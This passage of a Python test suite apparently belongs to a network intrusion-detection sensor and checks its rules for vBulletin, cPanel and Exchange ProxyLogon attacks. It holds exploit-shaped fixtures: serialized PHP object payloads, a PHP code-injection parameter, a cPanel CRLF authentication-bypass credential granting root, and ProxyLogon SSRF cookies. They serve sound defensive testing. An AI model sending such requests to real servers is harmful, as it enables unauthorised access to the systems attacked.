          b"%0A" in raw and _wp_codes(_wp_fire(raw), "HTTP-124") == [hw.HIGH])
    # a second, clean blockquote before the exploit one does not mask it.
    two = ('<blockquote cite="ok">a</blockquote>'
           '<blockquote cite="x\ny">' + _WP5_TAIL + '</blockquote>')
    check("HTTP-124 scans every blockquote",
          _wp_codes(_wp_fire(_wp_comment(two)), "HTTP-124") == [hw.HIGH])


# --- vBulletin tier (S1 HTTP-125, S2 HTTP-126) -----------------------------
_VB_OBJ = 'O:8:"stdClass":1:{s:1:"a";i:1;}'
_VB_TAG = '[ATTACH=CONFIG]n1[/ATTACH]'
_VB_SE = b"/ajax/render/contententry_editor"
_VB_WP = b"/ajax/render/widget_php"
_VB_B = b"----vb"


def _vb_C(cls, data):
    return 'C:%d:"%s":%d:{%s}' % (len(cls), cls, len(data), data)


def _vb_enc(s):
    return _wp_up.quote(s, safe='').encode()


def _vb_req(target, body=b"", ctype=b"application/x-www-form-urlencoded",
            method=b"POST", extra=b""):
    h = method + b" " + target + b" HTTP/1.1\r\nHost: forum.example\r\n" + extra
    if ctype and body:
        h += b"Content-Type: " + ctype + b"\r\n"
    if body:
        h += b"Content-Length: %d\r\n" % len(body)
    return h + b"\r\n" + body


def _vb_mp(name, val, filename=None):
    disp = b'form-data; name="' + name + b'"'
    if filename:
        disp += b'; filename="' + filename + b'"'
    return (b"--" + _VB_B + b"\r\nContent-Disposition: " + disp
            + b"\r\n\r\n" + val + b"\r\n--" + _VB_B + b"--\r\n")


def _vb_s1(val, idx='0', tag=False, field=None):
    f = field or ('conversation[attachments][%s][settings]' % idx)
    b = _vb_enc(f) + b"=" + _vb_enc(val)
    if tag:
        b = b"conversation%5Brawtext%5D=" + _vb_enc(_VB_TAG) + b"&" + b
    return b


def test_vb_grammar_port():
    # Every row measured against php-cli 8.3.6 via oracles/vb_php_oracle.php.
    fires = {
        "O: object": _VB_OBJ,
        "C: object": _vb_C("Foo", "abc"),
        "C: empty data": _vb_C("Foo", ""),
        "object in array": 'a:1:{i:0;%s}' % _VB_OBJ,
        "object 3 deep": 'a:1:{i:0;a:1:{i:0;a:1:{s:1:"k";%s}}}' % _VB_OBJ,
        "object as array value under string key":
            'a:1:{s:1:"k";%s}' % _VB_OBJ,
        # PHP 8.3 rejects a signed length; accepted here as a deliberate
        # superset for the older PHP vBulletin installs still run on.
        "O:+ signed length": 'O:+8:"stdClass":1:{s:1:"a";i:1;}',
        "C:+ signed length": 'C:+3:"Foo":3:{abc}',
        # PHP parses the value and only warns 'Extra data'.
        "trailing junk": _VB_OBJ + 'junk',
    }
    quiet = {
        "plain array": 'a:2:{i:0;s:3:"abc";i:1;i:7;}',
        "nested plain array": 'a:1:{i:0;a:1:{i:0;s:1:"x";}}',
        "scalar string": 's:3:"abc";',
        "scalar int": 'i:42;',
        "null": 'N;',
        "bool": 'b:0;',
        "empty": '',
        "lowercase o:": 'o:8:"stdClass":1:{s:1:"a";i:1;}',
        "lowercase c:": 'c:3:"Foo":3:{abc}',
        "leading space": ' ' + _VB_OBJ,
        "leading newline": '\n' + _VB_OBJ,
        "truncated object": 'O:8:"stdClass":1:{s:1:"a";',
        "class length mismatch": 'O:12:"stdClass":0:{}',
        "C: datalen short": 'C:3:"Foo":2:{abc}',
        "C: datalen long": 'C:3:"Foo":9:{abc}',
        "enum case": 'E:11:"Suit:Hearts";',
        "reference": 'r:1;',
        "array count mismatch": 'a:2:{i:0;i:1;}',
        "bare O:": 'O:',
        "class name starts with digit": 'O:4:"9abc":0:{}',
    }
    for label, v in fires.items():
        check(f"vb grammar fires on {label}",
              hw.vb_serialized_object(v.encode()) is not None)
    for label, v in quiet.items():
        check(f"vb grammar silent on {label}",
              hw.vb_serialized_object(v.encode()) is None)
    # the object is reported by kind and class, never by its bytes
    ev = hw.vb_serialized_object(_VB_OBJ.encode())
    check("vb grammar reports kind/class, not bytes",
          ev["kinds"] == ["O"] and ev["classes"] == ["stdClass"]
          and "value" not in ev)
    ev2 = hw.vb_serialized_object((_VB_OBJ + "junk").encode())
    check("vb grammar records trailing byte count", ev2["trailing_bytes"] == 4)
    # bounded: a hostile nesting depth is reported unparsed, never fired
    deep = 'a:1:{i:0;' * (hw.VB_UNSER_MAX_DEPTH + 10)
    deep += _VB_OBJ + '}' * (hw.VB_UNSER_MAX_DEPTH + 10)
    check("vb grammar is depth-bounded",
          hw.vb_serialized_object(deep.encode()) is None)


def test_vb_s1_fixtures():
    pos = [
        ("object, no tag", _vb_req(_VB_SE, _vb_s1(_VB_OBJ)), hw.HIGH),
        ("object + ATTACH=CONFIG",
         _vb_req(_VB_SE, _vb_s1(_VB_OBJ, tag=True)), hw.CRITICAL),
        ("nested object",
         _vb_req(_VB_SE, _vb_s1('a:1:{i:0;%s}' % _VB_OBJ)), hw.HIGH),
        ("C: object", _vb_req(_VB_SE, _vb_s1(_vb_C("Foo", "abc"))), hw.HIGH),
        ("index 7", _vb_req(_VB_SE, _vb_s1(_VB_OBJ, idx='7')), hw.HIGH),
        ("string index ab",
         _vb_req(_VB_SE, _vb_s1(_VB_OBJ, idx='ab')), hw.HIGH),
        ("O:+ length",
         _vb_req(_VB_SE, _vb_s1('O:+8:"stdClass":1:{s:1:"a";i:1;}')), hw.HIGH),
        ("trailing junk",
         _vb_req(_VB_SE, _vb_s1(_VB_OBJ + 'junk')), hw.HIGH),
        ("routestring in query",
         _vb_req(b"/index.php?routestring="
                 + _vb_enc('ajax/render/contententry_editor'),
                 _vb_s1(_VB_OBJ)), hw.HIGH),
        ("routestring in body",
         _vb_req(b"/index.php",
                 b"routestring=" + _vb_enc('ajax/render/contententry_editor')
                 + b"&" + _vb_s1(_VB_OBJ)), hw.HIGH),
        ("multipart text part",
         _vb_req(_VB_SE,
                 _vb_mp(b'conversation[attachments][0][settings]',
                        _VB_OBJ.encode()),
                 b"multipart/form-data; boundary=" + _VB_B), hw.HIGH),
    ]
    for label, raw, sev in pos:
        check(f"HTTP-125 fires on {label}",
              _wp_codes(_wp_fire(raw), "HTTP-125") == [sev])
    neg = [
        ("serialized array", _vb_req(_VB_SE,
                                     _vb_s1('a:2:{i:0;s:3:"abc";i:1;i:7;}'))),
        ("object in an unrelated field",
         _vb_req(_VB_SE, _vb_s1(_VB_OBJ,
                 field='conversation[attachments][0][nodeid]'))),
        ("object on another route",
         _vb_req(b"/ajax/render/something_else", _vb_s1(_VB_OBJ))),
        ("leading whitespace", _vb_req(_VB_SE, _vb_s1(' ' + _VB_OBJ))),
        ("lowercase o:",
         _vb_req(_VB_SE, _vb_s1('o:8:"stdClass":1:{s:1:"a";i:1;}'))),
        ("unterminated bracket name",
         _vb_req(_VB_SE, _vb_s1(_VB_OBJ,
                 field='conversation[attachments][0][settings'))),
        ("settings is not the leaf",
         _vb_req(_VB_SE, _vb_s1(_VB_OBJ,
                 field='conversation[attachments][0][settings][sub]'))),
        ("conversation[settings] at the wrong depth",
         _vb_req(_VB_SE, _vb_s1(_VB_OBJ, field='conversation[settings]'))),
        ("attachments[settings] with no index",
         _vb_req(_VB_SE, _vb_s1(_VB_OBJ,
                 field='conversation[attachments][settings]'))),
        ("dotted top-level name PHP rewrites",
         _vb_req(_VB_SE, _vb_s1(_VB_OBJ,
                 field='conversation.x[attachments][0][settings]'))),
        ("object in a multipart FILE part",
         _vb_req(_VB_SE,
                 _vb_mp(b'conversation[attachments][0][settings]',
                        _VB_OBJ.encode(), b"x.txt"),
                 b"multipart/form-data; boundary=" + _VB_B)),
        ("a GET with no body", _vb_req(_VB_SE, method=b"GET")),
    ]
    for label, raw in neg:
        check(f"HTTP-125 silent on {label}",
              _wp_codes(_wp_fire(raw), "HTTP-125") == [])
    # the escalation is the tag, and it is matched case-insensitively
    low = _vb_s1(_VB_OBJ)
    low = (b"conversation%5Brawtext%5D="
           + _vb_enc('[attach=config]n1[/attach]') + b"&" + low)
    check("HTTP-125 escalates on a lowercase attach tag",
          _wp_codes(_wp_fire(_vb_req(_VB_SE, low)), "HTTP-125")
          == [hw.CRITICAL])


def test_vb_s2_fixtures():
    code = b"widgetConfig%5Bcode%5D=" + _vb_enc('<?php echo 1;')
    pos = [
        ("route via path", _vb_req(_VB_WP, code)),
        ("routestring in query",
         _vb_req(b"/index.php?routestring=" + _vb_enc('ajax/render/widget_php'),
                 code)),
        ("routestring in body",
         _vb_req(b"/index.php",
                 b"routestring=" + _vb_enc('ajax/render/widget_php')
                 + b"&" + code)),
        ("widgetConfig[code] in a multipart text part",
         _vb_req(_VB_WP, _vb_mp(b'widgetConfig[code]', b'<?php echo 1;'),
                 b"multipart/form-data; boundary=" + _VB_B)),
        ("code in the query string",
         _vb_req(_VB_WP + b"?" + code)),
    ]
    for label, raw in pos:
        check(f"HTTP-126 fires on {label}",
              _wp_codes(_wp_fire(raw), "HTTP-126") == [hw.CRITICAL])
    neg = [
        ("an empty code", _vb_req(_VB_WP, b"widgetConfig%5Bcode%5D=")),
        ("code on another route",
         _vb_req(b"/ajax/render/widget_foo", code)),
        ("the route with no widgetConfig[code]",
         _vb_req(_VB_WP, b"somethingelse=1")),
        ("an unterminated widgetConfig[code name",
         _vb_req(_VB_WP, b"widgetConfig%5Bcode=" + _vb_enc('<?php echo 1;'))),
        # the CVE-2020-17496 shape, OUT by the preflight's correction: a
        # tabbed container with a PHP module child is a legitimate
        # sitebuilder setup and no fix is documented for it.
        ("the subWidgets tab-panel render (17496, OUT)",
         _vb_req(b"/ajax/render/widget_tabbedcontainer_tab_panel",
                 b"subWidgets%5B0%5D%5Btemplate%5D=widget_php"
                 b"&subWidgets%5B0%5D%5Bconfig%5D%5Bcode%5D="
                 + _vb_enc('<?php echo 1;'))),
        ("code in a multipart FILE part",
         _vb_req(_VB_WP,
                 _vb_mp(b'widgetConfig[code]', b'<?php echo 1;', b"x.php"),
                 b"multipart/form-data; boundary=" + _VB_B)),
    ]
    for label, raw in neg:
        check(f"HTTP-126 silent on {label}",
              _wp_codes(_wp_fire(raw), "HTTP-126") == [])
    # the session cookie is an annotation, never a gate: the finding stands
    # either way, and its presence only colours the evidence.
    with_cookie = _vb_req(_VB_WP, code,
                          extra=b"Cookie: bb_sessionhash=abc123\r\n")
    got = [f for f in hw.HttpWatch().feed("f", "c", "s", 80, with_cookie, True)
           if f.code == "HTTP-126"]
    check("HTTP-126 fires with a session cookie too", len(got) == 1)
    check("HTTP-126 annotates the session cookie",
          bool(got and got[0].evidence.get("vbulletin_session_cookie")))
    without = [f for f in hw.HttpWatch().feed("f", "c", "s", 80,
                                              _vb_req(_VB_WP, code), True)
               if f.code == "HTTP-126"]
    check("HTTP-126 annotation is false with no cookie",
          bool(without) and not without[0].evidence
          .get("vbulletin_session_cookie"))
    check("HTTP-126 never reports the code itself",
          bool(without) and "code" not in without[0].evidence
          and "<?php" not in repr(without[0].evidence))


def test_vb_registry():
    for code, cves in (("HTTP-125", {"CVE-2026-137330"}),
                       ("HTTP-126", {"CVE-2019-16759"})):
        d = hw.FINDING_REGISTRY.get(code)
        check(f"{code} registered", d is not None)
        if d:
            check(f"{code} CVE set", set(d.cves) == cves)
            for cv in d.cves:
                check(f"{code} catalog has {cv}", cv in hw.CVE_CATALOG)
    check("CVE-2019-16759 is pinned in KEV",
          hw.CVE_CATALOG["CVE-2019-16759"].get("kev") is True
          and hw.CVE_CATALOG["CVE-2019-16759"].get("kev_added")
          == "2021-11-03")
    check("CVE-2026-137330 is pinned not-KEV",
          hw.CVE_CATALOG["CVE-2026-137330"].get("kev") is False)
    for cv in ("CVE-2026-137330", "CVE-2019-16759"):
        check(f"{cv} pinned at 9.8", hw.CVE_CATALOG[cv]["score"] == 9.8)


# --- cPanel tier (X1 HTTP-127, X2 HTTP-128) --------------------------------
import base64 as _cp_b64


def _cp_fire(raw, port=2087):
    w = hw.HttpWatch()
    return {f.code: f for f in w.feed("f", "198.51.100.9", "203.0.113.5",
                                      port, raw, True)}


def _cp_req(cred_b64=None, cookie=None, method=b"GET", target=b"/",
            scheme=b"Basic", extra=b""):
    h = method + b" " + target + b" HTTP/1.1\r\nHost: whm.example\r\n"
    if cred_b64 is not None:
        h += b"Authorization: " + scheme + b" " + cred_b64 + b"\r\n"
    if cookie is not None:
        h += b"Cookie: " + cookie + b"\r\n"
    h += extra
    return h + b"\r\n"


# The published decoded credential, pinned so a change to the decode path or
# the trigger is caught here.
_CP_POC = (b"root:x\r\nsuccessful_internal_auth_with_timestamp=9999999999\r\n"
           b"user=root\r\ntfa_verified=1\r\nhasroot=1")


def test_cpanel_x1_fires():
    poc = _cp_b64.b64encode(_CP_POC)
    # the PoC on each native-cleartext and TLS-offload cPanel port
    for port in (2082, 2086, 2095, 2083, 2087, 2096):
        f = _cp_fire(_cp_req(poc), port).get("HTTP-127")
        check(f"HTTP-127 fires on the PoC on port {port}",
              f is not None and f.severity == hw.CRITICAL)
    # cookie context carries X1 off a cPanel port (e.g. behind a front end)
    f = _cp_fire(_cp_req(poc, cookie=b"whostmgrsession=abc123"), 80).get("HTTP-127")
    check("HTTP-127 fires via session cookie off-port", f is not None)
    for name in (b"cpsession", b"webmailsession"):
        f = _cp_fire(_cp_req(poc, cookie=name + b"=zz"), 80).get("HTTP-127")
        check(f"HTTP-127 fires via {name.decode()} cookie", f is not None)
    # CR-only and LF-only both trigger (wpautop-style standardisation aside,
    # cpsrvd splits on either)
    cr = _cp_b64.b64encode(b"root:x\rhasroot=1")
    lf = _cp_b64.b64encode(b"root:x\nuser=root")
    check("HTTP-127 fires on CR-only",
          _cp_fire(_cp_req(cr), 2087).get("HTTP-127") is not None)
    check("HTTP-127 fires on LF-only",
          _cp_fire(_cp_req(lf), 2087).get("HTTP-127") is not None)
    # CRLF in the user-id (before the colon) also injects
    uid = _cp_b64.b64encode(b"ro\r\not:x")
    check("HTTP-127 fires on CRLF in the user-id",
          _cp_fire(_cp_req(uid), 2087).get("HTTP-127") is not None)
    # evidence: never the decoded credential; CR/LF counted; injected names
    f = _cp_fire(_cp_req(poc), 2087)["HTTP-127"]
    ev = f.evidence
    check("HTTP-127 reports the CVE and KEV",
          ev.get("cve") == "CVE-2026-41940" and ev.get("kev") is True)
    check("HTTP-127 counts CR and LF", ev.get("cr_count") == 4 and ev.get("lf_count") == 4)
    check("HTTP-127 lists injected key names only",
          set(ev.get("injected_key_names") or []) ==
          {"successful_internal_auth_with_timestamp", "user",
           "tfa_verified", "hasroot"})
    blob = repr(ev)
    check("HTTP-127 never logs the decoded credential",
          b"successful_internal_auth_with_timestamp=9999999999" not in _CP_POC[:0]
          and "9999999999" not in blob and "root:x" not in blob)


def test_cpanel_x1_supersedes_x2():
    poc = _cp_b64.b64encode(_CP_POC)
    out = _cp_fire(_cp_req(poc), 2087)
    check("HTTP-127 supersedes HTTP-128 on the same request",
          "HTTP-127" in out and "HTTP-128" not in out)


def test_cpanel_x2_fires():
    # Any control byte in a decoded Basic credential, WITHOUT cPanel context.
    for label, cred in (("NUL", b"a:b\x00c"), ("TAB", b"a:b\tc"),
                        ("DEL", b"a:\x7f"), ("VT", b"a:\x0bb"),
                        ("CRLF", b"a:b\r\nc")):
        out = _cp_fire(_cp_req(_cp_b64.b64encode(cred)), 80)
        check(f"HTTP-128 fires on {label} off a cPanel port",
              "HTTP-128" in out and "HTTP-127" not in out)
    # a non-CRLF control byte WITH cPanel context still reports (generic
    # ground), as X2 rather than the CVE rule
    out = _cp_fire(_cp_req(_cp_b64.b64encode(b"a:b\x00c")), 2087)
    check("HTTP-128 covers a non-CRLF control byte in cPanel context",
          "HTTP-128" in out and "HTTP-127" not in out)
    f = _cp_fire(_cp_req(_cp_b64.b64encode(b"a:b\x00c")), 80)["HTTP-128"]
    check("HTTP-128 never logs the decoded credential",
          "a:b" not in repr(f.evidence))


def test_cpanel_lenient_base64():
    # URL-safe alphabet, missing padding, and internal whitespace all decode
    raw = b"root:x\r\nhasroot=1"
    std = _cp_b64.b64encode(raw)
    url = _cp_b64.urlsafe_b64encode(raw).rstrip(b"=")
    nopad = std.rstrip(b"=")
    spaced = std[:4] + b" " + std[4:]
    for label, tok in (("urlsafe-nopad", url), ("nopad", nopad),
                       ("internal-space", spaced)):
        check(f"HTTP-127 decodes {label}",
              _cp_fire(_cp_req(tok), 2087).get("HTTP-127") is not None)
    # a lone trailing base64 char is not decodable -> fires nothing
    check("undecodable token fires nothing",
          not ({"HTTP-127", "HTTP-128"} &
               set(_cp_fire(_cp_req(b"QQQQQ"), 2087))))


def test_cpanel_must_not_fire():
    neg = [
        ("normal creds", _cp_req(_cp_b64.b64encode(b"root:hunter2"))),
        ("UTF-8 user/pass",
         _cp_req(_cp_b64.b64encode("usér:pΓ€ss".encode()))),
        ("spaces in password", _cp_req(_cp_b64.b64encode(b"root:a b c"))),
        ("colon in password", _cp_req(_cp_b64.b64encode(b"user:a:b:c"))),
        ("colon in user-id (no CTL)",
         _cp_req(_cp_b64.b64encode(b"ro:ot:x"))),
        ("Bearer scheme", _cp_req(b"abc.def.ghi", scheme=b"Bearer")),
        ("Digest scheme",
         _cp_req(b'username="a"', scheme=b"Digest")),
        ("Negotiate scheme",
         _cp_req(_cp_b64.b64encode(b"a:b\r\nc"), scheme=b"Negotiate")),
        ("NTLM scheme",
         _cp_req(_cp_b64.b64encode(b"a:b\r\nc"), scheme=b"NTLM")),
        ("cookie, no hex tail, no CTL",
         _cp_req(_cp_b64.b64encode(b"root:hunter2"),
                 cookie=b"whostmgrsession=abc")),
        ("%0d%0a in the URL only", _cp_req(None, target=b"/x?a=%0d%0ab")),
    ]
    for label, raw in neg:
        out = _cp_fire(raw, 2087)
        check(f"cPanel rules silent on {label}",
              "HTTP-127" not in out and "HTTP-128" not in out)


def test_cpanel_annotations():
    poc = _cp_b64.b64encode(_CP_POC)
    # cookie value missing the ",<hex>" tail is annotated (never a gate)
    f = _cp_fire(_cp_req(poc, cookie=b"whostmgrsession=base64only"), 2087)["HTTP-127"]
    check("HTTP-127 annotates a cookie missing the hex tail",
          f.evidence.get("cookie_missing_hex_tail") is True)
    # a well-formed ",<hex>" tail is not flagged
    f2 = _cp_fire(_cp_req(poc, cookie=b"whostmgrsession=base,deadbeef12"), 2087)["HTTP-127"]
    check("HTTP-127 does not flag a present hex tail",
          not f2.evidence.get("cookie_missing_hex_tail"))
    # the POST /login/?login_only=1 precursor within 120 s is annotated on a
    # later request from the same client (one HttpWatch instance = state kept)
    w = hw.HttpWatch()
    login = _cp_req(None, method=b"POST", target=b"/login/?login_only=1")
    list(w.feed("f1", "198.51.100.9", "203.0.113.5", 2087, login, True))
    got = [f for f in w.feed("f2", "198.51.100.9", "203.0.113.5", 2087,
                             _cp_req(poc), True) if f.code == "HTTP-127"]
    check("HTTP-127 annotates a recent POST /login precursor",
          bool(got) and got[0].evidence.get("login_precursor_120s") is True)
    # the 307 /cpsess leak seen from the client is annotated forward
    w2 = hw.HttpWatch()
    resp = (b"HTTP/1.1 307 Temporary Redirect\r\n"
            b"Location: https://whm.example/cpsess1234567890/\r\n"
            b"Content-Length: 0\r\n\r\n")
    list(w2.feed("r1", "198.51.100.9", "203.0.113.5", 2087, resp, False))
    got2 = [f for f in w2.feed("r2", "198.51.100.9", "203.0.113.5", 2087,
                               _cp_req(poc), True) if f.code == "HTTP-127"]
    check("HTTP-127 annotates a prior /cpsess 307 leak",
          bool(got2) and got2[0].evidence.get("cpsess_leak_seen_from_client") is True)


def test_cpanel_registry():
    d1 = hw.FINDING_REGISTRY.get("HTTP-127")
    d2 = hw.FINDING_REGISTRY.get("HTTP-128")
    check("HTTP-127 registered CRITICAL/EXACT",
          d1 is not None and d1.severity == hw.CRITICAL
          and d1.confidence == hw.EXACT and set(d1.cves) == {"CVE-2026-41940"})
    check("HTTP-128 registered HIGH/EXACT, no CVE",
          d2 is not None and d2.severity == hw.HIGH and tuple(d2.cves) == ())
    m = hw.CVE_CATALOG["CVE-2026-41940"]
    check("CVE-2026-41940 pinned 9.8 CWE-306 KEV ransomware",
          m["score"] == 9.8 and m["cwe"] == "CWE-306" and m["kev"] is True
          and m.get("kev_added") == "2026-04-30"
          and m.get("kev_ransomware") is True)


# ---------------------------------------------------------------------------
# Preflight V: ProxyLogon write-stage annotation on HTTP-086
# (CVE-2021-26858 / CVE-2021-27065). Annotation only - no code of its own.
# ---------------------------------------------------------------------------
_PL_HOST = b"a]@exch01.example.test:444"
_PL_VER = b"#~1941997017"
PL_FIXTURES = {
    # name: (cookie value, parent fires, annotated)
    "POS1": (_PL_HOST + b"/ecp/DDI/DDIService.svc/SetObject?schema="
             b"ResetOABVirtualDirectory&msExchEcpCanary=PLACEHOLDER" + _PL_VER,
             True, True),
    "POS2": (_PL_HOST + b"/ecp/DDI/DDIService.svc/SetObject?schema="
             b"resetoabvirtualdirectory&msExchEcpCanary=PLACEHOLDER" + _PL_VER,
             True, True),
    "POS3": (_PL_HOST + b"%2Fecp%2FDDI%2FDDIService.svc%2FSetObject%3Fschema"
             b"%3DResetOABVirtualDirectory%26msExchEcpCanary%3DPLACEHOLDER"
             b"%23~1941997017", True, True),
    "NEG1": (_PL_HOST + b"/ecp/proxyLogon.ecp" + _PL_VER, True, False),
    "NEG2": (_PL_HOST + b"/ecp/DDI/DDIService.svc/SetObject?schema="
             b"OABVirtualDirectory&msExchEcpCanary=PLACEHOLDER" + _PL_VER,
             True, False),
    "NEG4": (_PL_HOST + b"/owa/DDI/DDIService.svc/SetObject?schema="
             b"ResetOABVirtualDirectory&msExchEcpCanary=PLACEHOLDER" + _PL_VER,
             True, False),
}
PL_RESET_TARGET = (b"/ecp/DDI/DDIService.svc/SetObject?schema="
                   b"ResetOABVirtualDirectory&msExchEcpCanary=PLACEHOLDER")


def _pl_req(cookie=None, target=b"/ecp/y.js", method=b"POST"):
    h = method + b" " + target + b" HTTP/1.1\r\nHost: exch.example.test\r\n"
    if cookie is not None:
        h += b"Cookie: " + cookie + b"\r\n"
    return h + b"Content-Length: 0\r\n\r\n"


def _pl_fire(raw, src="198.51.100.9", dst="203.0.113.5"):
    w = hw.HttpWatch()
    return [f for f in w.feed("pl", src, dst, 80, raw, True)
            if f.code == "HTTP-086"]


def _pl_h2(fields):
    st = hw.H2ConnectionState("plh2", synced=True)
    blk = b"".join(_hpack_literal(n, v) for n, v in fields)
    return [f for f in st.feed([hw.H2Frame(len(blk), hw.FRAME_HEADERS,
                                           hw.FLAG_END_HEADERS, 1, blk)],
                               from_client=True, now=1.0)
            if f.code == "HTTP-086"]


def test_proxylogon_stage_fixtures():
    for name, (val, parent, ann) in PL_FIXTURES.items():
        got = _pl_fire(_pl_req(b"X-BEResource=" + val))
        check(f"stage {name}: parent HTTP-086 fires", bool(got) == parent)
        stage = got[0].evidence.get("proxylogon_stage") if got else None
        check(f"stage {name}: annotated={ann}",
              (stage == "webshell_write") == ann)
        if ann and got:
            e = got[0].evidence
            check(f"stage {name}: carrier is the embedded back end",
                  e.get("proxylogon_stage_carrier") == "embedded_backend")
            check(f"stage {name}: attribution text exact",
                  e.get("proxylogon_stage_attribution") ==
                  "CVE-2021-26858/CVE-2021-27065 stage "
                  "(OAB virtual-directory reset via SSRF)")
            check(f"stage {name}: severity unchanged",
                  got[0].severity == hw.CRITICAL
                  and got[0].confidence == hw.EXACT)
            check(f"stage {name}: CVE list unchanged",
                  tuple(got[0].cves) == ("CVE-2021-26855",))
    # POS3 is the percent-encoded form: the rule's own single decode
    got = _pl_fire(_pl_req(b"X-BEResource=" + PL_FIXTURES["POS3"][0]))
    check("stage POS3: matched on the decoded form",
          got and got[0].evidence["evaluated_on"] == "percent_decoded")
    # NEG3: a legitimate admin reset, no injected cookie - nothing at all
    got = _pl_fire(_pl_req(b"ASP.NET_SessionId=abc; X-BEResource="
                           b"EXCH01~1942062522", target=PL_RESET_TARGET))
    check("stage NEG3: legitimate admin reset fires nothing", not got)
    got = _pl_fire(_pl_req(None, target=PL_RESET_TARGET))
    check("stage NEG3: no cookie at all fires nothing", not got)


def test_proxylogon_stage_outer_and_anon():
    # outer request-target superset: parent from the cookie, stage from the
    # outer target, labelled as such
    got = _pl_fire(_pl_req(b"X-BEResource=" + PL_FIXTURES["NEG1"][0],
                           target=PL_RESET_TARGET))
    check("stage outer: annotated on the outer request-target",
          got and got[0].evidence.get("proxylogon_stage") == "webshell_write")
    check("stage outer: carrier says outer_target",
          got and got[0].evidence.get("proxylogon_stage_carrier")
          == "outer_target")
    enc = (b"/ecp/DDI/DDIService.svc/SetObject%3Fschema%3DResetOAB"
           b"VirtualDirectory")
    got = _pl_fire(_pl_req(b"X-BEResource=" + PL_FIXTURES["NEG1"][0],
                           target=enc))
    check("stage outer: one percent-decode of the outer target",
          got and got[0].evidence.get("proxylogon_stage") == "webshell_write")
    # the embedded carrier wins when both hold
    got = _pl_fire(_pl_req(b"X-BEResource=" + PL_FIXTURES["POS1"][0],
                           target=PL_RESET_TARGET))
    check("stage outer: embedded carrier preferred when both match",
          got and got[0].evidence.get("proxylogon_stage_carrier")
          == "embedded_backend")
    # X-AnonResource-Backend is covered by the parent, so by the stage too
    got = _pl_fire(_pl_req(b"X-AnonResource-Backend="
                           + PL_FIXTURES["POS1"][0]))
    check("stage anon cookie: annotated",
          got and got[0].evidence.get("proxylogon_stage") == "webshell_write")
    got = _pl_fire(_pl_req(b"X-AnonResource-Backend="
                           + PL_FIXTURES["NEG2"][0]))
    check("stage anon cookie: Set stage not annotated",
          got and "proxylogon_stage" not in got[0].evidence)
    # one finding, never two
    got = _pl_fire(_pl_req(b"X-BEResource=" + PL_FIXTURES["POS1"][0]))
    check("stage: one HTTP-086 per cookie, no extra finding", len(got) == 1)
    check("stage: code count unchanged at 91",
          len(hw.FINDING_REGISTRY) == 91)
    # IPv6 endpoints, same verdicts
    for name, (val, parent, ann) in PL_FIXTURES.items():
        got = _pl_fire(_pl_req(b"X-BEResource=" + val),
                       src="2001:db8::9", dst="2001:db8::5")
        stage = got[0].evidence.get("proxylogon_stage") if got else None
        check(f"stage {name} over IPv6: same verdict",
              bool(got) == parent and (stage == "webshell_write") == ann)


def test_proxylogon_stage_h2c():
    for name, (val, parent, ann) in PL_FIXTURES.items():
        got = _pl_h2([(b":method", b"POST"), (b":path", b"/ecp/y.js"),
                      (b":authority", b"exch.example.test"),
                      (b"cookie", b"X-BEResource=" + val)])
        stage = got[0].evidence.get("proxylogon_stage") if got else None
        check(f"stage {name} h2c: parent={parent} annotated={ann}",
              bool(got) == parent and (stage == "webshell_write") == ann)
    got = _pl_h2([(b":method", b"POST"), (b":path", PL_RESET_TARGET),
                  (b":authority", b"exch.example.test")])
    check("stage NEG3 h2c: nothing fires", not got)
    got = _pl_h2([(b":method", b"POST"), (b":path", PL_RESET_TARGET),
                  (b"cookie", b"X-BEResource=" + PL_FIXTURES["NEG1"][0])])
    check("stage outer h2c: :path carries the superset",
          got and got[0].evidence.get("proxylogon_stage_carrier")
          == "outer_target")


def test_proxylogon_stage_matcher_units():
    L = hw.ps_like
    for t, p, want in [
        ("ResetOABVirtualDirectory", "*Reset*VirtualDirectory", True),
        ("RESETOABVIRTUALDIRECTORY", "*Reset*VirtualDirectory", True),
        ("ResetOWAVirtualDirectory", "*Reset*VirtualDirectory", True),
        ("OABVirtualDirectory", "*Reset*VirtualDirectory", False),
        ("ResetOABVirtualDirectoryX", "*Reset*VirtualDirectory", False),
        ("", "*", True), ("", "?", False), ("a", "?", True),
        ("abc", "a[b-c]c", True), ("adc", "a[b-c]c", False),
        ("a*c", "a`*c", True), ("abc", "a`*c", False),
        ("", "`", True), ("`", "`", False), ("abc`", "abc`", True),
        ("abc", "abc`", False),
    ]:
        check(f"ps_like({t!r}, {p!r}) == {want}", L(t, p) == want)
    M = hw.proxylogon_stage_match
    check("stage match: fragment ends the target",
          not M(b"/ecp/DDI/DDIService.svc/SetObject#?schema=ResetOAB"
                b"VirtualDirectory"))
    check("stage match: schema name case-insensitive",
          M(b"/ecp/ddi/ddiservice.svc/setobject?SCHEMA=ResetOAB"
            b"VirtualDirectory"))
    check("stage match: other parameter carrying the word does not count",
          not M(b"/ecp/DDI/DDIService.svc/SetObject?x=ResetOAB"
                b"VirtualDirectory"))
    check("stage match: no second decode of the schema value",
          not M(b"/ecp/DDI/DDIService.svc/SetObject?schema=%52esetOAB"
                b"VirtualDirectory"))
    check("embedded target: after the first @",
          hw.proxylogon_embedded_target(b"x@h:444/ecp/a") == b"/ecp/a")
    check("embedded target: a '/' in the junk before '@' is skipped",
          hw.proxylogon_embedded_target(b"a/b@h:444/ecp/a") == b"/ecp/a")
    check("embedded target: none without a path",
          hw.proxylogon_embedded_target(b"x@h:444") is None)
    check("CVE-2021-26857 deferred, parent only",
          "CVE-2021-26857" in hw.DEFERRED_CVES
          and "signature" in hw.DEFERRED_CVES["CVE-2021-26857"])
    for cve in ("CVE-2021-26858", "CVE-2021-27065"):
        check(f"{cve} deferred and names the annotation",
              "proxylogon_stage" in hw.DEFERRED_CVES.get(cve, ""))


def test_proxylogon_stage_survives_dedup():
    """The real chain from one client to one server: session establishment
    first, then the write stage. The attack dedup must not swallow the
    stage (found in the sealed lab), and must still rate-limit repeats."""
    w = hw.HttpWatch()
    src, dst = "198.51.100.9", "203.0.113.5"

    def send(val, fid, now):
        return [f for f in w.feed(fid, src, dst, 80,
                                  _pl_req(b"X-BEResource=" + val), True,
                                  now=now) if f.code == "HTTP-086"]
    a = send(PL_FIXTURES["NEG1"][0], "c1", 1.0)
    check("dedup: session-establishment HTTP-086 emitted", len(a) == 1)
    b = send(PL_FIXTURES["POS1"][0], "c2", 2.0)
    check("dedup: write stage surfaces after an unannotated HTTP-086",
          len(b) == 1 and b[0].evidence.get("proxylogon_stage")
          == "webshell_write")
    c = send(PL_FIXTURES["POS2"][0], "c3", 3.0)
